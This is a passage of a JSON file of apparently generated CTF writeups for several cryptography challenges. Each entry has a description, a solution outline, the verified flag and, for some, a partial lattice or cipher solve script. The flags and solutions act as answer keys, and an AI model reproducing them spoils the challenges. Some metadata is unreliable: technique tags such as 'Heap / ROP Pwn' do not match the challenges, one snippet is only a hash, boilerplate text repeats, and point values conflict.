    "summary": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here with",
    "objective": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.",
    "triage": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.",
    "approach": "This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.",
    "keySteps": [
      "A. Challenge Recovery Summary: This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved",
      "Challenge Description: > An old field cipher machine turned up in an archive, together with a stack of its traffic. The wiring diagram survived in full — but the page of the manual that describ",
      "Solution: #### Challenge Overview PALIMPSEST is a stateful wheel-cipher reconstruction challenge. The machine's public wiring was supplied, but its wheel-stepping algorithm was mis",
      "C. Missing Information: The historical conversation and supplied result were preserved without accessing or modifying live challenge infrastructure, re-solving the challenge, or inventing missin",
      "D. Documentation Status: Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authent"
    ],
    "codeSnippet": "cf5a01829d3798f5aa400ffe779433dd11a128ddff99298025cd948fa9ddac7d",
    "takeaway": "Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authentication parameters. The writeup is suitable for consolidation as a recovered draft, with the missing artifacts to be added if available.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Palimpsest"
      }
    ],
    "markdown": "# Palimpsest\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, RSA, ELF / Binary RE, Heap / ROP Pwn\n\n## Objective\nThis recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.\n\n## Triage & Recon\nThis recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.\n\n## Core Approach\nThis recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only. The challenge description and results below come from the December 27, 2026 PALIMPSEST conversation and the supplied recovery record, not from last year's challenges.\n\n## Key Steps\n1. A. Challenge Recovery Summary: This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved\n2. Challenge Description: > An old field cipher machine turned up in an archive, together with a stack of its traffic. The wiring diagram survived in full — but the page of the manual that describ\n3. Solution: #### Challenge Overview PALIMPSEST is a stateful wheel-cipher reconstruction challenge. The machine's public wiring was supplied, but its wheel-stepping algorithm was mis\n4. C. Missing Information: The historical conversation and supplied result were preserved without accessing or modifying live challenge infrastructure, re-solving the challenge, or inventing missin\n5. D. Documentation Status: Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authent\n\n## Solve Script / Commands\n```python\ncf5a01829d3798f5aa400ffe779433dd11a128ddff99298025cd948fa9ddac7d\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{the_quill_remembers_which_way_it_last_turned}\n```\n\n## Takeaway\nSolved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authentication parameters. The writeup is suitable for consolidation as a recovered draft, with the missing artifacts to be added if available.\n"
  },
  {
    "id": "cryptography-salt-lake-cipher",
    "slug": "salt-lake-cipher",
    "title": "Salt Lake Cipher",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra"
    ],
    "summary": "> Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The ",
    "objective": "> Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The surviving pages contain mathematical observations that appear unrelated, yet each experiment was part of a deliberate sequence. The researcher never wrote the report openly, and the only way to uncover its contents is to understand the experiments they left behind. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798292281281_f29710e7.json` (133,408 bytes) — Top-level JSON containing keys: `title`, `register`, `first_experiment`, `sealed_experiments` (44 entries, numbered 2–45), and `sealed_archive`",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2. Stage 2 — FC9 Instrument Dispatch Recovery: Inside `Salt Lake Cipher.json`, a noisy arithmetic bench and two noisy evaluation streams encode a symmetric sum $S(x)$ and product $M(x)$ of two degree-9 polynomials over an unknown prime field $\\m",
    "keySteps": [
      "Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note",
      "Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo"
    ],
    "codeSnippet": "[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11\n[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC\n\n[!!!] FOLIO 19 (TERMINAL FLAG):\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2. Official Challenge Category: Not explicitly stated in the original user request or uploaded JSON; inferred as Cryptography / Mathematical Cryptanalysis. 4. Full Script Inline Listings: `solve.py` (37 KB) and `solve_ac.py` (61 KB) are preserved verbatim on disk in the scratch directory rather than pasted inline in full to keep the writeup readable.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Salt Lake Cipher"
      }
    ],
    "markdown": "# Salt Lake Cipher\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra\n\n## Objective\n> Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The surviving pages contain mathematical observations that appear unrelated, yet each experiment was part of a deliberate sequence. The researcher never wrote the report openly, and the only way to uncover its contents is to understand the experiments they left behind. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798292281281_f29710e7.json` (133,408 bytes) — Top-level JSON containing keys: `title`, `register`, `first_experiment`, `sealed_experiments` (44 entries, numbered 2–45), and `sealed_archive`\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2. Stage 2 — FC9 Instrument Dispatch Recovery: Inside `Salt Lake Cipher.json`, a noisy arithmetic bench and two noisy evaluation streams encode a symmetric sum $S(x)$ and product $M(x)$ of two degree-9 polynomials over an unknown prime field $\\m\n\n## Key Steps\n1. Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note\n2. Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma\n3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo\n\n## Solve Script / Commands\n```python\n[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11\n[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC\n\n[!!!] FOLIO 19 (TERMINAL FLAG):\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2. Official Challenge Category: Not explicitly stated in the original user request or uploaded JSON; inferred as Cryptography / Mathematical Cryptanalysis. 4. Full Script Inline Listings: `solve.py` (37 KB) and `solve_ac.py` (61 KB) are preserved verbatim on disk in the scratch directory rather than pasted inline in full to keep the writeup readable.\n"
  },
  {
    "id": "cryptography-the-broken-compass-cryptography-bypass-ctf-2026-27",
    "slug": "the-broken-compass-cryptography-bypass-ctf-2026-27",
    "title": "The Broken Compass (Cryptography, Bypass CTF 2026–27)",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}",
    "techniques": [
      "VCD / Logic Trace",
      "ELF / Binary RE",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Classical Cryptanalysis: 20×20 Fleissner Turning-Grille Jigsaw Reconstruction, 4-Orbit Scar Recovery & Three-Burst Dial Decoding",
    "objective": "The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE). An approach-first solve exploits two structural invariants: (1) edge press marks and the REED copper rivet at (0,0) uniquely determine the 7-piece 20×20 jigsaw assembly via backtracking; and (2) the Fleissner 4-orbit invariant (each 4-rotation orbit contains exactly one aperture 'O') uniquely repairs all 25 single-orbit rust scars ('?'). Testing Dial I (WREN) on Burst I confirms CHECK/EMBER-27/ and chains exact rotation/scan parameters through Burst II (ACK/QUARRY-41/) and Burst III (CACHE/9/) to recover BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}.",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic",
      "Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary, and adjacent interior piece e",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.",
      "Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions o"
    ],
    "codeSnippet": "",
    "takeaway": "Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.\nConstraint-Satisfaction Pruning: Ordering backtracking variables by minimum domain size (REED=1 -> ASH/WREN/SILT=4) and pruning orbit violations early collapses a 7-piece 20×20 jigsaw to a single unique solution in milliseconds.\nHandshake & Integrity Checks: Always validate known-plaintext handshake headers (CHECK/EMBER-27/, ACK/QUARRY-41/, CACHE/9/) before accepting decoded outputs, eliminating false dials and decoy tokens.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Broken Compass (Cryptography, Bypass CTF 2026–27)"
      }
    ],
    "markdown": "# The Broken Compass (Cryptography, Bypass CTF 2026–27)\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** VCD / Logic Trace, ELF / Binary RE, SAT / Z3 Solver\n\n## Objective\nThe Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE). An approach-first solve exploits two structural invariants: (1) edge press marks and the REED copper rivet at (0,0) uniquely determine the 7-piece 20×20 jigsaw assembly via backtracking; and (2) the Fleissner 4-orbit invariant (each 4-rotation orbit contains exactly one aperture 'O') uniquely repairs all 25 single-orbit rust scars ('?'). Testing Dial I (WREN) on Burst I confirms CHECK/EMBER-27/ and chains exact rotation/scan parameters through Burst II (ACK/QUARRY-41/) and Burst III (CACHE/9/) to recover BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}.\n\n## Triage & Recon\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Key Steps\n1. Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic\n2. Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary, and adjacent interior piece e\n3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.\n4. Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions o\n\n## Verified Flag\n```text\nBYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}\n```\n\n## Takeaway\nExploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.\nConstraint-Satisfaction Pruning: Ordering backtracking variables by minimum domain size (REED=1 -> ASH/WREN/SILT=4) and pruning orbit violations early collapses a 7-piece 20×20 jigsaw to a single unique solution in milliseconds.\nHandshake & Integrity Checks: Always validate known-plaintext handshake headers (CHECK/EMBER-27/, ACK/QUARRY-41/, CACHE/9/) before accepting decoded outputs, eliminating false dials and decoy tokens.\n"
  },
  {
    "id": "cryptography-the-last-ration",
    "slug": "the-last-ration",
    "title": "The Last Ration",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Heap / ROP Pwn"
    ],
    "summary": "> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies li",
    "objective": "> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission. > > Flag format: BYPASS{...} Provided Resources: - Archive: `the_last_ration.zip` (uploaded copy: `media_1798356628038_bb22ea96.zip`, 57,667 bytes) containing: - `salt_lake.py` (2,621 bytes) - `quarantine_receipts.json` (115,567 bytes)",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus. Aligning the shared tickets via projective cross-ratios and solving a 231-dimensional Kannan embedding lattice with LLL recovers all 64 core byte pairs in dispatcher 0's order, which derives the key to verify and decrypt t",
    "keySteps": [
      "1. The Last Ration: Points: 200 Author: `jasuskixd`",
      "Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre",
      "Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-",
      "C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n"
    ],
    "codeSnippet": "import json\nimport random\n\nTAG_FIELD = 2147483647\nSCRATCH = \"/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch\"\n\nwith open(f\"{SCRATCH}/last_ration/quarantine_receipts.json\") as f:\n    data = json.load(f)\n\ndisp = data[\"dispatchers\"]\nt0, t1, t2 = disp[0][\"tickets\"], disp[1][\"tickets\"], disp[2][\"tickets\"]\n\ndef modinv(x, p=TAG_FIELD):\n    return pow(x % p, p - 2, p)\n\ndef cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):\n    num = ((x1 - x3) * (x2 - x4)) % p\n    den = ((x1 - x4) * (x2 - x3)) % p\n    return (num * modinv(den, p)) % p\n\ndef mobius_from_3(xs, ys, p=TAG_FIELD):\n    def to_01inf(p1, p2, p3):\n        a = (p2 - p3) % p\n        b = (-p1 * a) % p\n        c = (p2 - p1) % p\n        d = (-p3 * c) % p\n        return (a, b, c, d)\n    def inv_m(m):\n        a, b, c, d = m\n        return (d, (-b) % p, (-c) % p, a)\n    def mul_m(m1, m2):\n        a1, b1, c1, d1 = m1\n        a2, b2, c2, d2 = m2\n        return (\n            (a1*a2 + b1*c2) % p,\n            (a1*b2 + b1*d2) % p,\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author `jasuskixd`, and description). 5. Other Challenges: This conversation covers only The Last Ration. A separate `BYPASS_CTF_2026_Recovered_Writeups.md` already exists in the workspace root covering Overlook Milepost from a different session; it was left unmodified.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Last Ration"
      }
    ],
    "markdown": "# The Last Ration\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn\n\n## Objective\n> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission. > > Flag format: BYPASS{...} Provided Resources: - Archive: `the_last_ration.zip` (uploaded copy: `media_1798356628038_bb22ea96.zip`, 57,667 bytes) containing: - `salt_lake.py` (2,621 bytes) - `quarantine_receipts.json` (115,567 bytes)\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus. Aligning the shared tickets via projective cross-ratios and solving a 231-dimensional Kannan embedding lattice with LLL recovers all 64 core byte pairs in dispatcher 0's order, which derives the key to verify and decrypt t\n\n## Key Steps\n1. 1. The Last Ration: Points: 200 Author: `jasuskixd`\n2. Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre\n3. Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-\n4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n\n\n## Solve Script / Commands\n```python\nimport json\nimport random\n\nTAG_FIELD = 2147483647\nSCRATCH = \"/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch\"\n\nwith open(f\"{SCRATCH}/last_ration/quarantine_receipts.json\") as f:\n    data = json.load(f)\n\ndisp = data[\"dispatchers\"]\nt0, t1, t2 = disp[0][\"tickets\"], disp[1][\"tickets\"], disp[2][\"tickets\"]\n\ndef modinv(x, p=TAG_FIELD):\n    return pow(x % p, p - 2, p)\n\ndef cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):\n    num = ((x1 - x3) * (x2 - x4)) % p\n    den = ((x1 - x4) * (x2 - x3)) % p\n    return (num * modinv(den, p)) % p\n\ndef mobius_from_3(xs, ys, p=TAG_FIELD):\n    def to_01inf(p1, p2, p3):\n        a = (p2 - p3) % p\n        b = (-p1 * a) % p\n        c = (p2 - p1) % p\n        d = (-p3 * c) % p\n        return (a, b, c, d)\n    def inv_m(m):\n        a, b, c, d = m\n        return (d, (-b) % p, (-c) % p, a)\n    def mul_m(m1, m2):\n        a1, b1, c1, d1 = m1\n        a2, b2, c2, d2 = m2\n        return (\n            (a1*a2 + b1*c2) % p,\n            (a1*b2 + b1*d2) % p,\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}\n```\n\n## Takeaway\n1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author `jasuskixd`, and description). 5. Other Challenges: This conversation covers only The Last Ration. A separate `BYPASS_CTF_2026_Recovered_Writeups.md` already exists in the workspace root covering Overlook Milepost from a different session; it was left unmodified.\n"
  },
  {
    "id": "cryptography-the-shifting-transmission",
    "slug": "the-shifting-transmission",
    "title": "The Shifting Transmission",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}",
    "techniques": [
      "RSA",
      "DSP / Audio",
      "SAT / Z3 Solver"
    ],
    "summary": "> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission ex",
    "objective": "> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission. Reassemble the relay's changing key and recover what the survivors were trying to say. > > Everything you need is inside the video. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Shifting_Transmission.avi` (45,707,214 bytes, workspace folder `/home/gulshan/Downloads/ctf/Shifting Transition`)",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"exposures\"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker. The objective is to identify the 8 valid exposures, orient and order them to reconstruct the full 5×5 master grid, and decrypt the 40-symbol transmission to recover the flag. #### Tools Used - `ls`, `strings` (basic file and embedded-stri",
    "keySteps": [
      "Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans",
      "Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"expo",
      "Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g, k) in raw_plates.items() } def comp",
      "Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)): master_to_ch, ch_to_master, ok = {}, {",
      "Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range"
    ],
